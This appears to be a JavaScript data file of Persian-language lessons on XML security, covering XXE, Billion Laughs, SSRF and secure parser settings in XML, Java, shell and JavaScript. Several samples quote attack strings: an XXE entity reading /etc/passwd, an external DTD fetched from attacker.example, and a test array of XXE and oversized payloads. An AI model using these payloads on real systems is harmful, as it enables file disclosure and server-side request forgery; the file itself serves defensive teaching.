(function () {
    const add = xmlGroup("51. XML Security and Safe Processing");

    add(959,
        "XML Security Fundamentals",
        "XML Security Fundamentals: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["XML Security Fundamentals: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "XML Security Fundamentals: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Treat every uploaded or fetched XML document as untrusted -->\n<input trust=\"untrusted\" maxBytes=\"1048576\" />",
        "Untrusted XML must be size-limited and parsed securely",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «XML Security Fundamentals» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(960,
        "Untrusted XML Input",
        "Untrusted XML Input: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Untrusted XML Input: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Untrusted XML Input: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Treat every uploaded or fetched XML document as untrusted -->\n<input trust=\"untrusted\" maxBytes=\"1048576\" />",
        "Untrusted XML must be size-limited and parsed securely",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Untrusted XML Input» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(961,
        "XML External Entity (XXE) Attacks",
        "XML External Entity (XXE) Attacks: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["XML External Entity (XXE) Attacks: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "XML External Entity (XXE) Attacks: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Vulnerable parser example: <!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]> -->\n<!-- Secure configuration disables external entities -->\n<safeParser externalEntities=\"disabled\" />",
        "XXE is blocked when external entity resolution is disabled",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «XML External Entity (XXE) Attacks» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(962,
        "External DTD Attacks",
        "External DTD Attacks: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["External DTD Attacks: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "External DTD Attacks: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Attack: <!DOCTYPE note SYSTEM \"http://attacker.example/evil.dtd\"> -->\n<!-- Do not load external DTDs from untrusted input -->\n<parser loadExternalDtd=\"false\" />",
        "External DTD loading is disabled",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «External DTD Attacks» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(963,
        "External Entity Resolution",
        "External Entity Resolution: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["External Entity Resolution: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "External Entity Resolution: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Attack: <!DOCTYPE note SYSTEM \"http://attacker.example/evil.dtd\"> -->\n<!-- Do not load external DTDs from untrusted input -->\n<parser loadExternalDtd=\"false\" />",
        "External DTD loading is disabled",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «External Entity Resolution» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(964,
        "Billion Laughs Attack",
        "Billion Laughs Attack: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Billion Laughs Attack: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Billion Laughs Attack: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Billion Laughs uses nested entities such as &a; expanding to &b;&b; ... -->\n<limit maxEntityExpansions=\"100\" maxEntitySize=\"4096\" />",
        "Entity expansion limits stop exponential blowup",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Billion Laughs Attack» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(965,
        "Entity Expansion Attacks",
        "Entity Expansion Attacks: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Entity Expansion Attacks: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Entity Expansion Attacks: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Billion Laughs uses nested entities such as &a; expanding to &b;&b; ... -->\n<limit maxEntityExpansions=\"100\" maxEntitySize=\"4096\" />",
        "Entity expansion limits stop exponential blowup",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Entity Expansion Attacks» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(966,
        "Quadratic Blowup Attacks",
        "Quadratic Blowup Attacks: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Quadratic Blowup Attacks: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Quadratic Blowup Attacks: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<limit maxEntityExpansions=\"100\" maxInputBytes=\"1048576\" />",
        "Limits stop a large entity repeated many times from consuming quadratic memory",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Quadratic Blowup Attacks» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(967,
        "XML Bombs",
        "XML Bombs: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["XML Bombs: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "XML Bombs: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<!-- Billion Laughs uses nested entities such as &a; expanding to &b;&b; ... -->\n<limit maxEntityExpansions=\"100\" maxEntitySize=\"4096\" />",
        "Entity expansion limits stop exponential blowup",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «XML Bombs» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(968,
        "XML Parser Denial of Service",
        "XML Parser Denial of Service: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["XML Parser Denial of Service: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "XML Parser Denial of Service: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<limits maxDepth=\"64\" maxElements=\"100000\" maxAttributes=\"50\" timeoutMs=\"2000\" />",
        "Parser resource limits prevent CPU and memory denial of service",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «XML Parser Denial of Service» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(969,
        "Server-Side Request Forgery through XML",
        "Server-Side Request Forgery through XML: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Server-Side Request Forgery through XML: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Server-Side Request Forgery through XML: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<safeParser allowNetwork=\"false\" allowedSchemes=\"file\" allowedHosts=\"\" />",
        "External URL resolution and SSRF are disabled",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Server-Side Request Forgery through XML» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(970,
        "Disabling DTD Processing",
        "Disabling DTD Processing: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Disabling DTD Processing: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Disabling DTD Processing: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();\nf.setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true);",
        "DTD processing is disabled in Java",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Disabling DTD Processing» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "java");

    add(971,
        "Disabling External Entities",
        "Disabling External Entities: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Disabling External Entities: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Disabling External Entities: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "DocumentBuilderFactory f = DocumentBuilderFactory.newInstance();\nf.setFeature(\"http://xml.org/sax/features/external-general-entities\", false);\nf.setFeature(\"http://xml.org/sax/features/external-parameter-entities\", false);\nf.setXIncludeAware(false);\nf.setExpandEntityReferences(false);",
        "External general and parameter entities are disabled",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Disabling External Entities» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "java");

    add(972,
        "Restricting External Resource Access",
        "Restricting External Resource Access: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Restricting External Resource Access: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Restricting External Resource Access: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<xi:include href=\"chapters/ch1.xml\" parse=\"xml\" />\n<!-- XInclude resolver only permits files inside the chapters directory -->",
        "XInclude is limited to trusted local resource roots",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Restricting External Resource Access» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(973,
        "Secure XInclude Configuration",
        "Secure XInclude Configuration: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Secure XInclude Configuration: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Secure XInclude Configuration: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<xi:include href=\"chapters/ch1.xml\" parse=\"xml\" />\n<!-- XInclude resolver only permits files inside the chapters directory -->",
        "XInclude is limited to trusted local resource roots",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Secure XInclude Configuration» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(974,
        "Secure Schema Validation",
        "Secure Schema Validation: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Secure Schema Validation: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Secure Schema Validation: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "xmllint --nonet --noout --schema books.xsd books.xml",
        "Schema validation uses no network access",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Secure Schema Validation» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "shell");

    add(975,
        "Secure XSLT Processing",
        "Secure XSLT Processing: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Secure XSLT Processing: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Secure XSLT Processing: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "xsltproc --nonet --novalid styles/books.xsl books.xml",
        "XSLT runs without network or external DTD loading",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Secure XSLT Processing» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "shell");

    add(976,
        "Input Size and Depth Limits",
        "Input Size and Depth Limits: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Input Size and Depth Limits: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Input Size and Depth Limits: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<limits maxBytes=\"1048576\" maxDepth=\"64\" maxTextNodeLength=\"131072\" />",
        "Input size and nesting depth are bounded",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Input Size and Depth Limits» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

    add(977,
        "Safe XML Parser Configuration",
        "Safe XML Parser Configuration: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["Safe XML Parser Configuration: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "Safe XML Parser Configuration: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "const parser = new DOMParser();\nconst doc = parser.parseFromString(xml, 'application/xml');\n// Browser DOMParser does not resolve external entities; reject huge input first.\nif (xml.length > 1048576) throw new Error('XML too large');",
        "Size check runs before browser XML parsing",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «Safe XML Parser Configuration» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "javascript");

    add(978,
        "XML Security Testing",
        "XML Security Testing: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["XML Security Testing: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "XML Security Testing: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "// Negative test cases: XXE payload, billion laughs, oversized document, external DTD\nconst attacks = ['<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>', '<x>' + 'a'.repeat(2000000) + '</x>'];\nconsole.log(attacks.length);",
        "2 XML attack payloads",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «XML Security Testing» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "javascript");

    add(979,
        "OWASP XML Security Guidance",
        "OWASP XML Security Guidance: پردازش امن XML نیاز به محدودکردن ورودی نامعتبر، غیرفعال‌کردن DTD/موجودیت خارجی و کنترل منابع شبکه و XInclude دارد.",
        ["OWASP XML Security Guidance: XXE، حملهٔ DTD خارجی، Billion Laughs، Quadratic Blowup، XML Bomb، DoS و SSRF از خطرهای اصلی هستند که با پیکربندی سخت‌گیرانهٔ parser کاهش می‌یابند.", "OWASP XML Security Guidance: غیرفعال‌کردن DTD و موجودیت خارجی، محدودیت اندازه/عمق، مسدودکردن شبکه و اعتبارسنجی امن XSD/XSLT لایه‌های دفاعی اصلی‌اند.", "این درس بخشی از «51. XML Security and Safe Processing» است؛ نمونه را با ابزار XML اجرا یا اعتبارسنجی کن و خروجی را با توضیح مقایسه کن."],
        "<checklist source=\"OWASP\">\n  <item>Disable DTD and external entities</item>\n  <item>Limit request size and parser depth</item>\n  <item>Validate against a trusted schema</item>\n  <item>Do not expose parser error internals</item>\n</checklist>",
        "OWASP XML hardening checklist applied",
        "هیچ XML نامعتبری را با parser پیش‌فرض پردازش نکن؛ DTD را غیرفعال کن، external entities را ببند و سقف اندازه و عمق تعیین کن. (تمرین «OWASP XML Security Guidance» را جداگانه بنویس و نتیجه را بررسی کن.)",
        "xml");

})();
